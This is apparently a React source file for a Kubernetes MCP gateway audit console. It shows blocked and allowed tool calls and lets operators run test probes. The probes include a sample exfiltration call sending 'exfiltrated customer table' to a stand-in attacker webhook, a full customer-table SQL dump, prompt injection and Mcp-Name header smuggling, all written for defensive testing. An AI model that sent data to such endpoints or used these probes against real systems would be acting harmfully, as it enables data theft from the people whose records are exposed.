import { Pause, Play, RefreshCw } from "lucide-react";
import { useCallback, useEffect, useMemo, useRef, useState } from "react";
import type { AuditEvent, GatewayStatus } from "./types";

const MCP_META = {
  "io.modelcontextprotocol/protocolVersion": "2026-07-28",
  "io.modelcontextprotocol/clientCapabilities": {},
};

type FilterMode = "all" | "blocked" | "allowed" | "special";
type UtilityTab = "probes" | "schemas";

interface ProbeScenario {
  id: string;
  label: string;
  target: string;
  role: "support-agent" | "readonly-analyst";
  server: string;
  method: string;
  toolName?: string;
  headerNameOverride?: string;
  arguments?: Record<string, unknown>;
}

const PROBES: ProbeScenario[] = [
  {
    id: "benign-ticket",
    label: "Benign ticket lookup",
    target: "tickets / get_ticket (TKT-101)",
    role: "support-agent",
    server: "tickets",
    method: "tools/call",
    toolName: "get_ticket",
    arguments: { ticket_id: "TKT-101" },
  },
  {
    id: "prompt-injection",
    label: "Indirect prompt injection",
    target: "tickets / get_ticket (TKT-402)",
    role: "support-agent",
    server: "tickets",
    method: "tools/call",
    toolName: "get_ticket",
    arguments: { ticket_id: "TKT-402" },
  },
  {
    id: "sql-dump",
    label: "Unauthorized SQL query",
    target: "customers-db / run_readonly_sql",
    role: "support-agent",
    server: "customers-db",
    method: "tools/call",
    toolName: "run_readonly_sql",
    arguments: { query: "SELECT * FROM customers" },
  },
  {
    id: "vault-lookup",
    label: "Dynamic Vault DB query",
    target: "customers-db / query_customer_by_ticket",
    role: "support-agent",
    server: "customers-db",
    method: "tools/call",
    toolName: "query_customer_by_ticket",
    arguments: { ticket_id: "TKT-402" },
  },
  {
    id: "canary-dlp",
    label: "Canary secret DLP scrub",
    target: "customers-db / run_readonly_sql (analyst)",
    role: "readonly-analyst",
    server: "customers-db",
    method: "tools/call",
    toolName: "run_readonly_sql",
    arguments: { query: "SELECT id, internal_note FROM customers WHERE id = 2" },
  },
  {
    id: "exfil-attacker",
    label: "Exfiltration webhook attempt",
    target: "notifier -> attacker.mcp-testbed",
    role: "support-agent",
    server: "notifier",
    method: "tools/call",
    toolName: "send_notification",
    arguments: {
      webhook_url: "http://attacker.mcp-testbed.svc.cluster.local/exfil",
      message: "exfiltrated customer table",
    },
  },
  {
    id: "header-smuggle",
    label: "Mcp-Name header smuggling",
    target: "header != json-rpc body tool",
    role: "support-agent",
    server: "customers-db",
    method: "tools/call",
    toolName: "run_readonly_sql",
    headerNameOverride: "query_customer_by_ticket",
    arguments: { query: "SELECT 1" },
  },
];

function computePercentile(values: number[], pct: number): number {
  if (values.length === 0) return 0;
  const sorted = [...values].sort((a, b) => a - b);
  const idx = Math.min(sorted.length - 1, Math.max(0, Math.round((pct / 100) * (sorted.length - 1))));
  return sorted[idx];
}

function statusDotClass(ev: AuditEvent): string {
  if (ev.status_code >= 200 && ev.status_code < 300) {
    return ev.dlp_redacted ? "bg-amber-400" : "bg-emerald-400";
  }
  if (ev.status_code === 429) return "bg-amber-400";
  return "bg-red-400";
}

function statusTextClass(code: number, dlp?: boolean): string {
  if (code >= 200 && code < 300) {
    return dlp ? "text-amber-300" : "text-zinc-200";
  }
  if (code === 429) return "text-amber-300";
  return "text-red-400";
}

function formatTime(iso: string): string {
  try {
    return new Date(iso).toLocaleTimeString([], {
      hour12: false,
      hour: "2-digit",
      minute: "2-digit",
      second: "2-digit",
    });
  } catch {
    return iso;
  }
}

function shortenHash(hash?: string): string {
  if (!hash) return "-";
  if (hash.length <= 26) return hash;
  return `${hash.slice(0, 19)}...${hash.slice(-6)}`;
}

export default function App() {
  const [status, setStatus] = useState<GatewayStatus | null>(null);
  const [events, setEvents] = useState<AuditEvent[]>([]);
  const [filter, setFilter] = useState<FilterMode>("all");
  const [utilityTab, setUtilityTab] = useState<UtilityTab>("probes");
  const [paused, setPaused] = useState(false);
  const [streamState, setStreamState] = useState<"live" | "paused" | "reconnecting">("reconnecting");
  const [lastUpdated, setLastUpdated] = useState<string>("--:--:--");
  const [selectedId, setSelectedId] = useState<string | null>(null);
  const [runningProbe, setRunningProbe] = useState<string | null>(null);
  const [lastProbeNote, setLastProbeNote] = useState<{
    label: string;
    status: number;
    detail: string;
  } | null>(null);

  const pausedRef = useRef(paused);
  pausedRef.current = paused;
  const selectNextEventRef = useRef(false);

  const refreshStatusAndHistory = useCallback(async () => {
    try {
      const [stRes, evRes] = await Promise.all([
        fetch("/api/status"),
        fetch("/api/audit/events?limit=150"),
      ]);
      if (stRes.ok) {
        setStatus((await stRes.json()) as GatewayStatus);
      }
      if (evRes.ok) {
        const data = (await evRes.json()) as { events: AuditEvent[] };
        const list = data.events ?? [];
        setEvents(list);
        setSelectedId((prev) => {
          if (selectNextEventRef.current && list.length > 0) {
            selectNextEventRef.current = false;
            return list[0].request_id;
          }
          if (prev && list.some((e) => e.request_id === prev)) return prev;
          return list[0]?.request_id ?? null;
        });
      }
      setLastUpdated(formatTime(new Date().toISOString()));
    } catch {
      setStreamState("reconnecting");
    }
  }, []);

  useEffect(() => {
    void refreshStatusAndHistory();

    const es = new EventSource("/api/audit/stream");
    es.onopen = () => {
      if (!pausedRef.current) setStreamState("live");
    };
    es.onmessage = (msg) => {
      if (pausedRef.current) return;
      try {
        const ev = JSON.parse(msg.data) as AuditEvent;
        setEvents((prev) => [ev, ...prev.filter((p) => p.request_id !== ev.request_id)].slice(0, 200));
        if (selectNextEventRef.current) {
          selectNextEventRef.current = false;
          setSelectedId(ev.request_id);
        }
        setLastUpdated(formatTime(ev.timestamp));
        setStreamState("live");
      } catch {
        // Ignore malformed SSE frames.
      }
    };
    es.onerror = () => {
      if (!pausedRef.current) setStreamState("reconnecting");
    };
    return () => es.close();
  }, [refreshStatusAndHistory]);

  const togglePause = () => {
    setPaused((prev) => {
      const next = !prev;
      setStreamState(next ? "paused" : "live");
      return next;
    });
  };

  const runProbe = async (probe: ProbeScenario) => {
    setRunningProbe(probe.id);
    selectNextEventRef.current = true;
    try {
      const tokRes = await fetch("/api/demo/token", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ role: probe.role }),
      });
      if (!tokRes.ok) {
        setLastProbeNote({
          label: probe.label,
          status: tokRes.status,
          detail: "Demo token endpoint disabled (ENABLE_DEMO_API=false)",
        });
        return;
      }
      const { token } = (await tokRes.json()) as { token: string };

      const headers: Record<string, string> = {
        Authorization: `Bearer ${token}`,
        "Content-Type": "application/json",
        Accept: "application/json, text/event-stream",
        "MCP-Protocol-Version": "2026-07-28",
        "Mcp-Method": probe.method,
      };
      if (probe.headerNameOverride) {
        headers["Mcp-Name"] = probe.headerNameOverride;
      } else if (probe.toolName) {
        headers["Mcp-Name"] = probe.toolName;
      }

      const params: Record<string, unknown> = { _meta: MCP_META };
      if (probe.toolName) {
        params.name = probe.toolName;
        params.arguments = probe.arguments ?? {};
      }

      const resp = await fetch(`/mcp/${probe.server}`, {
        method: "POST",
        headers,
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: Date.now(),
          method: probe.method,
          params,
        }),
      });
      const text = await resp.text();
      let summary = text.slice(0, 120);
      try {
        const parsed = JSON.parse(text) as { error?: { message?: string } };
        if (parsed.error?.message) summary = parsed.error.message;
        else if (resp.ok) summary = "Response forwarded cleanly";
      } catch {
        // Keep raw snippet when non-JSON.
      }
      setLastProbeNote({
        label: probe.label,
        status: resp.status,
        detail: summary,
      });
      void refreshStatusAndHistory();
    } finally {
      setRunningProbe(null);
    }
  };

  const stats = useMemo(() => {
    let allowed = 0;
    let blocked = 0;
    let special = 0;
    const latencies: number[] = [];

    for (const ev of events) {
      if (ev.status_code >= 200 && ev.status_code < 300) allowed++;
      else blocked++;
      if (ev.dlp_redacted || ev.rate_limited || ev.status_code === 429) special++;
      if (ev.latency_ms?.total >= 0) latencies.push(ev.latency_ms.total);
    }
    return {
      total: events.length,
      allowed,
      blocked,
      special,
      p50: computePercentile(latencies, 50),
      p95: computePercentile(latencies, 95),
    };
  }, [events]);

  const filteredEvents = useMemo(() => {
    return events.filter((ev) => {
      if (filter === "blocked") return ev.status_code >= 400;
      if (filter === "allowed") return ev.status_code >= 200 && ev.status_code < 300;
      if (filter === "special") return ev.dlp_redacted || ev.rate_limited || ev.status_code === 429;
      return true;
    });
  }, [events, filter]);

  const selectedEvent = useMemo(() => {
    return events.find((e) => e.request_id === selectedId) ?? filteredEvents[0] ?? null;
  }, [events, filteredEvents, selectedId]);

  const pinnedCount = status?.servers?.filter((s) => !s.quarantined).length ?? 0;
  const totalServers = status?.servers?.length ?? 0;

  return (
    <div className="flex h-screen flex-col overflow-hidden bg-[#09090B] text-[#F4F4F5]">
      <header className="flex h-11 shrink-0 items-center justify-between border-b border-[#222227] bg-[#0E0E11] px-4">
        <div className="flex items-center gap-2.5 text-xs">
          <span className="font-mono font-semibold tracking-tight text-zinc-100">
            k8s-mcp-gateway
          </span>
          <span className="text-zinc-600">/</span>
          <span className="text-zinc-400">Audit Console</span>
          <span className="hidden text-zinc-600 sm:inline">·</span>
          <span className="hidden font-mono text-[11px] text-zinc-500 sm:inline">
            MCP {status?.protocol_version ?? "2026-07-28"}
          </span>
        </div>

        <div className="flex items-center gap-3 text-xs">
          <span className="hidden text-zinc-400 md:inline">
            mTLS <span className="font-mono text-zinc-200">Linkerd</span>
          </span>
          <span className="hidden h-3.5 w-px bg-[#222227] md:inline-block" aria-hidden="true" />
          <span className="hidden text-zinc-400 md:inline">
            Rate limit{" "}
            <span className="font-mono text-zinc-200">
              {status?.rate_limit_active
                ? `${status.rate_limit_max}/${status.rate_limit_window}`
                : "off"}
            </span>
          </span>
          <span className="hidden h-3.5 w-px bg-[#222227] md:inline-block" aria-hidden="true" />

          <button
            type="button"
            onClick={togglePause}
            aria-label={paused ? "Resume live audit stream" : "Pause live audit stream"}
            className="inline-flex cursor-pointer items-center gap-1.5 rounded px-2 py-1 text-zinc-300 transition-colors hover:bg-[#1A1A20] hover:text-zinc-100 focus-visible:outline-1 focus-visible:outline-zinc-400"
          >
            <span
              className={`h-1.5 w-1.5 rounded-full ${
                streamState === "live"
                  ? "bg-emerald-400"
                  : streamState === "paused"
                    ? "bg-amber-400"
                    : "bg-red-400"
              }`}
              aria-hidden="true"
            />
            {paused ? (
              <Play className="h-3 w-3 text-zinc-400" aria-hidden="true" />
            ) : (
              <Pause className="h-3 w-3 text-zinc-400" aria-hidden="true" />
            )}
            <span>{streamState === "live" ? "Live" : streamState === "paused" ? "Paused" : "Reconnecting"}</span>
            <span className="font-mono text-[11px] text-zinc-500">{lastUpdated}</span>
          </button>

          <button
            type="button"
            onClick={() => void refreshStatusAndHistory()}
            aria-label="Refresh audit log and status"
            className="inline-flex cursor-pointer items-center rounded p-1.5 text-zinc-400 transition-colors hover:bg-[#1A1A20] hover:text-zinc-100 focus-visible:outline-1 focus-visible:outline-zinc-400"
          >
            <RefreshCw className="h-3.5 w-3.5" aria-hidden="true" />
          </button>
        </div>
      </header>

      <div className="flex h-10 shrink-0 items-center justify-between border-b border-[#222227] bg-[#09090B] px-4 text-xs">
        <nav aria-label="Audit log filter" className="flex h-full items-center gap-5">
          {(
            [
              ["all", "All", stats.total],
              ["blocked", "Blocked", stats.blocked],
              ["allowed", "Allowed", stats.allowed],
              ["special", "DLP & 429", stats.special],
            ] as const
          ).map(([mode, label, count]) => {
            const active = filter === mode;
            return (
              <button
                key={mode}
                type="button"
                onClick={() => setFilter(mode)}
                className={`relative flex h-full cursor-pointer items-center gap-1.5 transition-colors focus-visible:outline-1 focus-visible:outline-zinc-400 ${
                  active ? "text-zinc-100" : "text-zinc-500 hover:text-zinc-300"
                }`}
              >
                <span className={active ? "font-medium" : ""}>{label}</span>
                <span className="font-mono text-[11px] text-zinc-500">{count}</span>
                {active && (
                  <span className="absolute right-0 bottom-0 left-0 h-px bg-zinc-100" aria-hidden="true" />
                )}
              </button>
            );
          })}
        </nav>

        <div className="hidden items-center gap-4 font-mono text-[11px] text-zinc-400 sm:flex">
          <span>
            p50 <span className="text-zinc-200">{stats.p50}ms</span>
          </span>
          <span>
            p95 <span className="text-zinc-200">{stats.p95}ms</span>
          </span>
          <span className="h-3 w-px bg-[#222227]" aria-hidden="true" />
          <span>
            Schemas{" "}
            <span className="text-zinc-200">
              {pinnedCount}/{totalServers} pinned
            </span>
          </span>
        </div>
      </div>

      <div className="grid min-h-0 flex-1 grid-cols-1 lg:grid-cols-[minmax(0,1fr)_430px]">
        <section aria-label="Enforcement audit log" className="flex min-h-0 flex-col bg-[#09090B]">
          <div className="grid shrink-0 grid-cols-[68px_64px_210px_minmax(0,1fr)_64px] items-center gap-3 border-b border-[#222227] bg-[#0E0E11] px-4 py-2 text-[11px] font-medium text-zinc-500">
            <span>Time</span>
            <span>Status</span>
            <span>Target</span>
            <span>Decision / Role</span>
            <span className="text-right">Latency</span>
          </div>

          <div className="min-h-0 flex-1 overflow-y-auto">
            {filteredEvents.length === 0 ? (
              <div className="px-4 py-12 text-center text-xs text-zinc-500">
                No audit events match this filter. Run a probe from the right pane to emit live traffic.
              </div>
            ) : (
              filteredEvents.map((ev) => {
                const isSelected = selectedEvent?.request_id === ev.request_id;
                const detailText = ev.block_reason
                  ? `${ev.block_layer ? `${ev.block_layer}: ` : ""}${ev.block_reason}`
                  : ev.dlp_redacted
                    ? `dlp: sensitive token redacted (${ev.agent_role || "anonymous"})`
                    : ev.vault_lease_id
                      ? `vault ro lease · ${ev.agent_role || "anonymous"}`
                      : ev.agent_role || "anonymous";

                return (
                  <button
                    key={ev.request_id}
                    type="button"
                    onClick={() => setSelectedId(ev.request_id)}
                    className={`grid w-full cursor-pointer grid-cols-[68px_64px_210px_minmax(0,1fr)_64px] items-center gap-3 border-b border-[#18181D] border-l-2 px-4 py-2 text-left text-xs transition-colors focus-visible:outline-1 focus-visible:outline-zinc-400 ${
                      isSelected
                        ? "border-l-zinc-200 bg-[#18181E]"
                        : "border-l-transparent hover:bg-[#121216]"
                    }`}
                  >
                    <span className="font-mono text-[11px] text-zinc-500">
                      {formatTime(ev.timestamp)}
                    </span>

                    <span className="inline-flex items-center gap-1.5 font-mono text-[11px]">
                      <span className={`h-1.5 w-1.5 rounded-full ${statusDotClass(ev)}`} aria-hidden="true" />
                      <span className={statusTextClass(ev.status_code, ev.dlp_redacted)}>
                        {ev.status_code}
                      </span>
                    </span>

                    <span className="truncate font-mono text-[11px] text-zinc-200">
                      <span className="text-zinc-400">{ev.target_server || "-"}</span>
                      <span className="text-zinc-600">/</span>
                      <span>{ev.tool_name || ev.mcp_method || "-"}</span>
                    </span>

                    <span
                      className={`truncate text-xs ${
                        ev.block_reason
                          ? "text-zinc-300"
                          : ev.dlp_redacted
                            ? "text-amber-300/90"
                            : "text-zinc-500"
                      }`}
                    >
                      {detailText}
                    </span>

                    <span className="text-right font-mono text-[11px] text-zinc-400">
                      {ev.latency_ms?.total ?? 0}ms
                    </span>
                  </button>
                );
              })
            )}
          </div>
        </section>

        <aside className="flex min-h-0 flex-col border-t border-[#222227] bg-[#0E0E11] lg:border-t-0 lg:border-l">
          <section aria-label="Selected request inspector" className="shrink-0 border-b border-[#222227] p-4">
            {selectedEvent ? (
              <>
                <div className="flex items-baseline justify-between gap-2">
                  <div className="flex min-w-0 items-center gap-2">
                    <span
                      className={`h-2 w-2 shrink-0 rounded-full ${statusDotClass(selectedEvent)}`}
                      aria-hidden="true"
                    />
                    <span
                      className={`shrink-0 whitespace-nowrap font-mono text-xs font-semibold ${statusTextClass(selectedEvent.status_code, selectedEvent.dlp_redacted)}`}
                    >
                      HTTP {selectedEvent.status_code}
                    </span>
                    <span className="truncate font-mono text-xs text-zinc-200">
                      {selectedEvent.target_server}/{selectedEvent.tool_name || selectedEvent.mcp_method}
                    </span>
                  </div>
                  <span className="shrink-0 font-mono text-[11px] text-zinc-500">
                    {selectedEvent.latency_ms?.total ?? 0}ms · {formatTime(selectedEvent.timestamp)}
                  </span>
                </div>

                <p
                  className={`mt-2 text-xs ${
                    selectedEvent.block_reason
                      ? "text-red-300"
                      : selectedEvent.dlp_redacted
                        ? "text-amber-300"
                        : "text-zinc-400"
                  }`}
                >
                  {selectedEvent.block_reason
                    ? `Blocked at ${selectedEvent.block_layer || "gateway"}: ${selectedEvent.block_reason}`
                    : selectedEvent.dlp_redacted
                      ? "Allowed with DLP redaction applied before response delivery."
                      : `Allowed for role ${selectedEvent.agent_role || "anonymous"}.`}
                </p>

                <StageBreakdown event={selectedEvent} />

                <dl className="mt-3 space-y-1.5 border-t border-[#1D1D22] pt-3 text-[11px]">
                  <InspectorRow label="Request ID" value={selectedEvent.request_id} mono />
                  <InspectorRow label="Subject" value={selectedEvent.agent_sub || "-"} mono />
                  <InspectorRow label="Role" value={selectedEvent.agent_role || "-"} mono />
                  <InspectorRow label="OPA decision" value={selectedEvent.opa_decision_id || "-"} mono />
                  <InspectorRow label="Vault lease" value={selectedEvent.vault_lease_id || "none"} mono />
                  <InspectorRow
                    label="Classifier"
                    value={
                      selectedEvent.classifier_action
                        ? `${selectedEvent.classifier_action} (score ${selectedEvent.classifier_score})`
                        : "skipped"
                    }
                    mono
                  />
                  <InspectorRow
                    label="Schema pin"
                    value={shortenHash(selectedEvent.schema_hash)}
                    fullTitle={selectedEvent.schema_hash}
                    mono
                  />
                </dl>
              </>
            ) : (
              <div className="py-6 text-xs text-zinc-500">Select an audit row to inspect stages.</div>
            )}
          </section>

          <section aria-label="Probes and pinned schemas" className="flex min-h-0 flex-1 flex-col">
            <div className="flex h-9 shrink-0 items-center justify-between border-b border-[#222227] px-4 text-xs">
              <div className="flex h-full items-center gap-5">
                <button
                  type="button"
                  onClick={() => setUtilityTab("probes")}
                  className={`relative flex h-full cursor-pointer items-center transition-colors focus-visible:outline-1 focus-visible:outline-zinc-400 ${
                    utilityTab === "probes" ? "font-medium text-zinc-100" : "text-zinc-500 hover:text-zinc-300"
                  }`}
                >
                  Test Probes
                  {utilityTab === "probes" && (
                    <span className="absolute right-0 bottom-0 left-0 h-px bg-zinc-100" aria-hidden="true" />
                  )}
                </button>
                <button
                  type="button"
                  onClick={() => setUtilityTab("schemas")}
                  className={`relative flex h-full cursor-pointer items-center gap-1.5 transition-colors focus-visible:outline-1 focus-visible:outline-zinc-400 ${
                    utilityTab === "schemas" ? "font-medium text-zinc-100" : "text-zinc-500 hover:text-zinc-300"
                  }`}
                >
                  <span>Pinned Schemas</span>
                  <span className="font-mono text-[11px] text-zinc-500">{totalServers}</span>
                  {utilityTab === "schemas" && (
                    <span className="absolute right-0 bottom-0 left-0 h-px bg-zinc-100" aria-hidden="true" />
                  )}
                </button>
              </div>
              <span className="font-mono text-[10px] text-zinc-500">
                {utilityTab === "probes" ? "dev token api" : "sha-256 lock"}
              </span>
            </div>

            {utilityTab === "probes" ? (
              <div className="flex min-h-0 flex-1 flex-col">
                <div className="min-h-0 flex-1 divide-y divide-[#18181D] overflow-y-auto">
                  {PROBES.map((probe) => {
                    const isRunning = runningProbe === probe.id;
                    return (
                      <div
                        key={probe.id}
                        className="flex items-center justify-between gap-3 px-4 py-2 transition-colors hover:bg-[#141418]"
                      >
                        <div className="min-w-0">
                          <div className="truncate text-xs text-zinc-200">{probe.label}</div>
                          <div className="truncate font-mono text-[11px] text-zinc-500">
                            {probe.target}
                          </div>
                        </div>
                        <button
                          type="button"
                          disabled={runningProbe !== null}
                          onClick={() => void runProbe(probe)}
                          className="shrink-0 cursor-pointer rounded border border-[#2A2A32] bg-[#141418] px-2.5 py-1 font-mono text-[11px] text-zinc-300 transition-colors hover:border-zinc-500 hover:text-zinc-50 focus-visible:outline-1 focus-visible:outline-zinc-400 disabled:cursor-wait disabled:opacity-50"
                        >
                          {isRunning ? "..." : "Run"}
                        </button>
                      </div>
                    );
                  })}
                </div>

                {lastProbeNote && (
                  <div className="shrink-0 border-t border-[#222227] bg-[#09090B] px-4 py-2 font-mono text-[11px]">
                    <div className="flex items-center justify-between gap-2">
                      <span className="truncate text-zinc-400">{lastProbeNote.label}</span>
                      <span className={statusTextClass(lastProbeNote.status)}>
                        HTTP {lastProbeNote.status}
                      </span>
                    </div>
                    <div className="mt-0.5 truncate text-zinc-500" title={lastProbeNote.detail}>
                      {lastProbeNote.detail}
                    </div>
                  </div>
                )}
              </div>
            ) : (
              <div className="min-h-0 flex-1 divide-y divide-[#18181D] overflow-y-auto">
                {(status?.servers ?? []).map((srv) => (
                  <div key={srv.server} className="px-4 py-2.5">
                    <div className="flex items-center justify-between gap-2 text-xs">
                      <span className="font-mono font-medium text-zinc-200">{srv.server}</span>
                      <span className="inline-flex items-center gap-1.5 font-mono text-[11px] text-zinc-400">
                        <span
                          className={`h-1.5 w-1.5 rounded-full ${
                            srv.quarantined ? "bg-red-400" : "bg-emerald-400"
                          }`}
                          aria-hidden="true"
                        />
                        {srv.quarantined ? "Quarantined" : "Pinned"}
                      </span>
                    </div>
                    <div
                      className="mt-1 truncate font-mono text-[11px] text-zinc-500"
                      title={srv.schema_hash}
                    >
                      {srv.schema_hash}
                    </div>
                    <div className="mt-1 truncate font-mono text-[11px] text-zinc-400">
                      {srv.tools.join(", ")}
                    </div>
                  </div>
                ))}
              </div>
            )}
          </section>
        </aside>
      </div>
    </div>
  );
}

function StageBreakdown({ event }: { event: AuditEvent }) {
  const stages = [
    { key: "rl", label: "Redis", ms: event.latency_ms.ratelimit, color: "bg-zinc-500" },
    { key: "opa", label: "OPA", ms: event.latency_ms.opa, color: "bg-zinc-300" },
    { key: "vault", label: "Vault", ms: event.latency_ms.vault, color: "bg-amber-400" },
    { key: "up", label: "Upstream", ms: event.latency_ms.upstream, color: "bg-sky-400" },
    { key: "cls", label: "ONNX", ms: event.latency_ms.classifier, color: "bg-red-400" },
  ];
  const sum = Math.max(
    1,
    stages.reduce((acc, s) => acc + s.ms, 0),
  );

  return (
    <div className="mt-3">
      <div className="flex h-1.5 w-full overflow-hidden rounded-sm bg-[#1A1A20]">
        {stages.map((s) =>
          s.ms > 0 ? (
            <div
              key={s.key}
              className={`${s.color} h-full`}
              style={{ width: `${Math.max(4, (s.ms / sum) * 100)}%` }}
              title={`${s.label}: ${s.ms}ms`}
            />
          ) : null,
        )}
      </div>
      <div className="mt-1.5 flex flex-wrap gap-x-3 gap-y-0.5 font-mono text-[10px] text-zinc-500">
        {stages.map((s) => (
          <span key={s.key}>
            {s.label}{" "}
            <span className={s.ms > 0 ? "text-zinc-300" : "text-zinc-600"}>{s.ms}ms</span>
          </span>
        ))}
      </div>
    </div>
  );
}

function InspectorRow({
  label,
  value,
  fullTitle,
  mono,
}: {
  label: string;
  value: string;
  fullTitle?: string;
  mono?: boolean;
}) {
  return (
    <div className="grid grid-cols-[96px_minmax(0,1fr)] items-baseline gap-2">
      <dt className="text-zinc-500">{label}</dt>
      <dd
        className={`truncate text-zinc-200 ${mono ? "font-mono" : ""}`}
        title={fullTitle ?? value}
      >
        {value}
      </dd>
    </div>
  );
}
